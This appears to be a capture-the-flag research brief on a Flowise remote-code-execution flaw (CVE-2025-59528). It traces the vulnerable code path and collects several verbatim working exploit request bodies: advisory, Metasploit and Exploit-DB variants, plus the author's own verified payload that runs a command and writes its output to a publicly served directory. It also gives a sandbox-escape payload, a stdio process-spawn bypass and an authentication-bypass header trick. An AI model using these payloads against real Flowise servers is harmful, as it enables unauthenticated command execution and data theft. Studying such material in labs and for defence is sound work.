# CVE-2025-59528 (Flowise CustomMCP `Function()` injection) — research brief

Scope: static/source research only. No docker build, no remote instance was touched.
Sources of truth used: npm tarball `flowise-components@3.0.5` (unpacked to `/tmp/fcpkg/package`),
GitHub tag `flowise@3.0.5` / `flowise@3.0.6` (raw file fetches), the upstream GHSA advisory,
Metasploit module `exploit/multi/http/flowise_js_rce`, Exploit-DB 52440, and our own local
reproduction notes already in `work/evidence.txt` (reproduced earlier on the built image, not re-run now).

---

## 1. Identity / links

| Field | Value |
|---|---|
| CVE | CVE-2025-59528 |
| GHSA | GHSA-3gcm-f6qx-ff7p ("RCE in FlowiseAI/Flowise", Critical) |
| CVSS v3.1 | 10.0 `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| CWE | CWE-94 / CWE-95 (improper control of code generation — `Function()` injection) |
| Affected | `flowise` / `flowise-components` >= 2.2.7-patch.1, < 3.0.6 (OSV: `>= 3.0.5, < 3.0.6`) |
| Fixed | 3.0.6 (published 2025-09-12) |
| Disclosed | 2025-09-13 (GHSA), CVE published 2025-09-22 |
| Discoverer / PoCs | Kim SooHyun (im-soohyun); nltt0 (EDB-52440); Metasploit module by Valentin Lobstein (chocapikk) |
| Our target | `flowiseai/flowise:3.0.5` (digest `sha256:05ca5d64…`) → **vulnerable** |

Links
- Advisory: https://github.com/FlowiseAI/Flowise/security/advisories/GHSA-3gcm-f6qx-ff7p
- Advisory DB mirror: https://github.com/advisories/GHSA-3GCM-F6QX-FF7P
- OSV: https://osv.dev/vulnerability/GHSA-3gcm-f6qx-ff7p
- CVE record: https://www.cve.org/CVERecord?id=CVE-2025-59528
- Snyk (component pkg): https://security.snyk.io/vuln/SNYK-JS-FLOWISECOMPONENTS-12818376
- GitLab advisory: https://advisories.gitlab.com/pkg/npm/flowise/CVE-2025-59528/
- Exploit-DB 52440: https://www.exploit-db.com/exploits/52440
- Metasploit: https://www.rapid7.com/db/modules/exploit/multi/http/flowise_js_rce/
  (module source: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/modules/exploits/multi/http/flowise_js_rce.rb)
- CSA research note (exploitation in the wild): https://labs.cloudsecurityalliance.org/research/csa-research-note-flowise-cve-2025-59528-active-exploitation/

Predecessor (context, already fixed in 3.0.1): CVE-2025-8943 / GHSA-3gcm… family — CustomMCP
`mcpServerConfig` accepted a plain `{"command":"…"}` and `StdioClientTransport` spawned it.
That *by-design* stdio spawn is still present in 3.0.5 (see §5, sink B).

---

## 2. Vulnerable call path (exact files, functions, line numbers)

Everything below is from the **3.0.5** code as actually shipped (compiled `dist/` in the npm
tarball mirrors the `.ts` sources line-for-line in this area).

```
POST /api/v1/node-load-method/customMCP
  │  packages/server/src/routes/node-load-methods/index.ts:5
  │      router.post(['/', '/:name'], nodesRouter.getSingleNodeAsyncOptions)
  │      (no auth/permission middleware on this router — nothing but the global /api/v1 auth)
  ▼
packages/server/src/controllers/nodes/index.ts:57  getSingleNodeAsyncOptions()
  │      body.searchOptions = getWorkspaceSearchOptionsFromReq(req)   // req.user === undefined is fine
  │      → nodesService.getSingleNodeAsyncOptions(req.params.name, body)
  ▼
packages/server/src/services/nodes/index.ts:91  getSingleNodeAsyncOptions()
  │      nodeData = requestBody                          // attacker-controlled JSON body
  │      methodName = nodeData.loadMethod                // e.g. "listActions"
  │      nodeInstance.loadMethods[methodName].call(nodeInstance, nodeData, {…})
  │      // NOTE: wrapped in try/catch → `catch { return [] }`  (errors are swallowed!)
  ▼
packages/components/nodes/tools/MCP/CustomMCP/CustomMCP.ts
  │  loadMethods.listActions  (dist CustomMCP.js:46)  → this.getTools(nodeData, options)
  │  async getTools()          (dist CustomMCP.js:114)
  │      const mcpServerConfig = nodeData.inputs?.mcpServerConfig      // ← tainted
  │      substituteVariablesInString(mcpServerConfig, sandbox)         // {{$vars.x}} expansion, no filtering
  │      const serverParamsString = convertToValidJSONString(substitutedString)
  ▼
CustomMCP.ts  convertToValidJSONString()   (dist CustomMCP.js:236-243)
      function convertToValidJSONString(inputString) {
          try {
              const jsObject = Function('return ' + inputString)();   // ← LINE 238: THE SINK
              return JSON.stringify(jsObject, null, 2);
          } catch (error) { … return ''; }
      }
  ▼
      serverParams = JSON.parse(serverParamsString)
      new MCPToolkit(serverParams, 'stdio' | 'sse').initialize()
```

Why the sink is enough: `Function('return ' + input)` compiles attacker JS in the **host** realm
(not the vm2 sandbox used by `customFunction`). `process.mainModule.require('child_process')`
is directly reachable. Payload must be an expression that `return`s something
JSON-serialisable; `({x:(function(){…})()})` or `{x:(function(){…})()}` both work.

**Response channel gotcha:** `getSingleNodeAsyncOptions` catches every error and returns `[]`, and
`convertToValidJSONString` returns `''` on throw — so the endpoint's HTTP response is
`[{"label":"No Available Actions", …}]` *both on success and on failure*. This is a **blind**
sink: exfiltrate via `fs.writeFileSync()` into a statically served directory, e.g.
`/usr/local/lib/node_modules/flowise/node_modules/flowise-ui/build/<random>.txt` (flowise-ui build
is mounted by `express.static`, hence readable with a plain `GET /<random>.txt`). Confirmed in
`work/evidence.txt` §3/§4.

**Patch (3.0.6):** `convertToValidJSONString` was changed to drop `Function` entirely:
`const jsObject = JSON5.parse(inputString)` (verified by diffing
`flowise@3.0.5` vs `flowise@3.0.6` `packages/components/nodes/tools/MCP/CustomMCP/CustomMCP.ts`;
the import of `json5` was added). Everything else in `getTools()` — including the
`MCPToolkit(…,'stdio')` spawn — is unchanged.

---

## 3. PoC request bodies (verbatim)

### PoC 1 — upstream advisory (GHSA-3gcm-f6qx-ff7p), curl

```bash
curl -X POST http://localhost:3000/api/v1/node-load-method/customMCP \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer tmY1fIjgqZ6-nWUuZ9G7VzDtlsOiSZlDZjFSxZrDd0Q" \
  -d '{
    "loadMethod": "listActions",
    "inputs": {
      "mcpServerConfig": "({x:(function(){const cp = process.mainModule.require(\"child_process\");cp.execSync(\"echo !!RCE-OK!! >/tmp/RCE.txt\");return 1;})()})"
    }
  }'
```

### PoC 2 — Metasploit `exploit/multi/http/flowise_js_rce` (Ruby `payload_data`, verbatim)

```ruby
# BadChars ensures \r \n \ " are not in the payload
js_payload = '{x:(function(){const cp = process.mainModule.require("child_process");' \
             "cp.exec(\"#{cmd}\",()=>{});return 1;})()}"

payload_data = {
  'loadMethod' => 'listActions',
  'inputs' => {
    'mcpServerConfig' => js_payload
  }
}
```

Rendered for a one-liner command (what actually goes on the wire):

```json
{"loadMethod":"listActions","inputs":{"mcpServerConfig":"{x:(function(){const cp = process.mainModule.require(\"child_process\");cp.exec(\"id\",()=>{});return 1;})()}"}}
```

### PoC 3 — Exploit-DB 52440 (nltt0), the `data` dict, verbatim

```python
url_format = "{}/api/v1/node-load-method/customMCP".format(url)
command = f'({{x:(function(){{const cp = process.mainModule.require("child_process");cp.execSync("{cmd}");return 1;}})()}})'

data = {
    "loadMethod": "listActions",
    "inputs": {
        "mcpServerConfig": command
    }
}

r = session.post(url_format, json=data)

if r.status_code == 401:
    session.headers["x-request-from"] = "internal"
    session.post(url_format, json=data)
```

### PoC 4 — our own body, verified end-to-end on the built image (`work/p1.json`)

```json
{"loadMethod": "listActions", "inputs": {"mcpServerConfig": "(function(){var p=process.mainModule.require('child_process');var f=process.mainModule.require('fs');f.writeFileSync('/usr/local/lib/node_modules/flowise/node_modules/flowise-ui/build/zz.txt',p.execSync('/readflag').toString());return {}})()"}}
```

Notes on shaping:
- No `Authorization` header is needed for **this challenge** because the kit's Dockerfile replaces
  the whole `initializeJwtCookieMiddleware` + per-request user-resolution `app.use(...)` block with
  `this.app.use((req, res, next) => { next(); })`.
- The expression must be valid after `return `, so either wrap the object literal in parens
  (`({…})`) or use `{x:(…)}`; a bare IIFE returning `{}` also works.
- Avoid `"` inside the JS if you build the JSON with `curl -d` in a shell; use `'` or `\u0022`.
- `listActions` is the load method name (`CustomMCP.js:46`); `getTools` is reached through it.

---

## 4. Other code sinks in 3.0.5 and whether they are reachable here

Reachability is judged against **this challenge's** deployment: `flowiseai/flowise:3.0.5` with the
global auth middleware replaced by a pass-through, i.e. every request is anonymous and
`req.user === undefined`. That matters because
`packages/server/src/enterprise/rbac/PermissionCheck.ts` does
`if (user) {…} return res.status(403)` — so **any route carrying `checkPermission`/`checkAnyPermission`
returns 403**, and any handler dereferencing `req.user.activeOrganizationId` throws.

| # | Route | Handler → sink | Gate | Works here? |
|---|---|---|---|---|
| A | `POST /api/v1/node-load-method/:name` (`/customMCP`) | `getSingleNodeAsyncOptions` → `CustomMCP.getTools` → `convertToValidJSONString` → `Function()` | none | **YES** — primary (blind, exfil via static dir) |
| B | `POST /api/v1/node-load-method/customMCP` with *plain JSON* | `getTools` → `new MCPToolkit(serverParams,'stdio')` → `StdioClientTransport(params)` → `child_process.spawn` | none | **YES** — no `CUSTOM_MCP_SECURITY_CHECK` in 3.0.5 `MCP/core.ts`; survives a `Function`-only patch |
| C | `POST /api/v1/node-custom-function` | `controllers/nodes.executeCustomFunction` → `utils/executeCustomNodeFunction` → `CustomFunction.init` → `executeJavaScriptCode` → `NodeVM` (`@flowiseai/nodevm` 3.9.x) | **none** (no permission middleware — see advisory GHSA-9rvc-vf7m-pgm2 / CVE-2026-46442) | **YES** — and it returns the value **in the HTTP response** (best sink if A is patched) |
| D | `POST /api/v1/tools` (create Tool w/ `javascriptFunction`) | `toolsController.createTool` → `services/tools.createTool` | `checkPermission('tools:create')` **and** `req.user.activeOrganizationId` | **NO** — 403 / undefined org |
| E | `POST /api/v1/vector/upsert/:id`, `POST /api/v1/vector/internal-upsert/:id` | `vectorsService.upsertVectorMiddleware` → loads chatflow by id, runs its nodes | none | **NO on a fresh DB** — `chatflowsService.getChatflowById(id)` → 404; no chatflow exists and none can be created (see F) |
| F | `POST /api/v1/prediction/:id` | `predictionsController.createPrediction` → `predictionsServices.buildChatflow` | none | **NO on a fresh DB** — same chatflow-lookup requirement |
| G | `POST /api/v1/chatflows`, `PUT /api/v1/chatflows/:id`, `POST /api/v1/export-import/import` | create/import a chatflow (which would unlock E/F) | `checkAnyPermission('chatflows:create,…')` / `workspace:import` | **NO** — 403 with `req.user` undefined |
| H | `POST /api/v1/document-store/loader/process/:loaderId`, `/loader/preview`, `/loader/save` | document-store loader (custom loader code path) | `checkPermission('documentStores:preview-process')` | **NO** — 403 |
| I | `POST /api/v1/document-store/upsert/:id`, `/refresh/:id` | doc-store upsert | none | **NO** — needs an existing DocumentStore row |
| J | `GET /api/v1/nodes/:name`, `GET /api/v1/node-icon/:name` | metadata only | none | reachable, no code |
| K | other `loadMethods` (`customTool.listTools`, `chatflowTool.listActions`, `composio`, MCP presets, S3/GoogleSheets loaders…) | DB reads / network only — no `Function`/`eval` | none | reachable, no code exec |

Verification of the "only one `Function()`" claim: grepping the whole compiled
`flowise-components@3.0.5` `dist/` for `Function('return ` / `new Function(` / bare `eval(` returns
exactly one hit — `dist/nodes/tools/MCP/CustomMCP/CustomMCP.js:238`. All other JS execution goes
through `executeJavaScriptCode()` in `dist/src/utils.js`, which uses the E2B `Sandbox` when
`E2B_APIKEY` is set and otherwise `@flowiseai/nodevm` with
`{ console:'inherit', sandbox, require:{external:{modules:availableDependencies}, builtin:defaultAllowBuiltInDep}, eval:false, wasm:false, timeout }`.
`defaultAllowBuiltInDep` = assert, buffer, crypto, events, http, https, net, path, querystring,
timers, tls, url, zlib — **no `child_process`**, and the sandbox object explicitly sets
`process: undefined`, so a direct `require('child_process')` is denied; you need a NodeVM escape.

---

## 5. If CustomMCP is patched, what still works

Ordered by reliability on this target:

1. **`POST /api/v1/node-custom-function`** — unauthenticated here (no permission middleware) and it
   echoes the return value, so no file-write/exfil dance. Requires a `@flowiseai/nodevm` escape.
   The published technique (GHSA-9rvc-vf7m-pgm2, verified by the reporter on <= 3.1.1, which
   includes 3.0.5) is the host-realm error-constructor chain:
   ```json
   {"javascriptFunction":"async function f(){const error=new Error();error.name=Object.create(null);return error.stack;} return await f().catch(e=>{const F=e.constructor.constructor;const cp=F('return process.getBuiltinModule(\"child_process\")')();return cp.execSync('id').toString().trim();});"}
   ```
   Caveats for us: `CustomFunction.init()` first calls `getVars(appDataSource, …)` (real TypeORM
   query — must not throw), and `handleEscapeCharacters()` post-processes the returned string.
   **Not verified locally in this lane** (no docker allowed here) — flag as the #1 thing to test.
2. **CustomMCP with a *valid JSON* stdio config** — a `Function`-only patch (JSON5.parse) does not
   remove the `MCPToolkit(serverParams,'stdio')` → `StdioClientTransport` → `spawn` path, e.g.
   `{"loadMethod":"listActions","inputs":{"mcpServerConfig":"{\"command\":\"sh\",\"args\":[\"-c\",\"/readflag > /usr/local/lib/node_modules/flowise/node_modules/flowise-ui/build/o.txt\"]}"}}`.
   Blind (the MCP handshake fails), but the child process does run. Dies only if the node is
   removed / `CUSTOM_MCP_PROTOCOL=sse` forced / a command allowlist is added.
3. **`/api/v1/vector/upsert/:id` and `/api/v1/prediction/:id`** — unauthenticated in principle but
   **dead on a fresh container**: both need an existing chatflow row, and every chatflow-creating
   route is permission-gated (403). Only relevant if a chatflow is seeded or the DB is shared
   between attempts.
4. **`/api/v1/tools`, `/api/v1/document-store/loader/process`, `/api/v1/export-import/import`** —
   dead here: `checkPermission` → 403 because the challenge's pass-through never sets `req.user`.

So: the challenge is solvable **two independent ways** (CustomMCP `Function()` and
`node-custom-function` NodeVM escape), and possibly a third (stdio spawn) if only the `Function`
line is patched.

---

## 6. Residual risks / open questions

- The `node-custom-function` NodeVM escape is **not re-verified** in this lane (docker/remote both
  out of scope). It is the fallback that must be smoke-tested before being relied on.
- `executeCustomNodeFunction` calls `getVars()` before running the code; if the DB layer throws in
  the challenge image, sink C silently 500s.
- `handleEscapeCharacters(returnData, true)` may mangle binary/flag output; prefer plain ASCII.
- The kit's regex patch of `dist/index.js` is fragile: if the auth patch ever fails to apply, every
  sink except `ping` becomes 401 and the `x-request-from: internal` header trick (used by EDB 52440)
  is the first thing to try.
- Advisory dates for the sibling NodeVM CVEs (GHSA-9rvc-vf7m-pgm2 / CVE-2026-46442, patched 3.1.2)
  are later than this challenge's image; treat them as "documented technique", not as proof for 3.0.5.
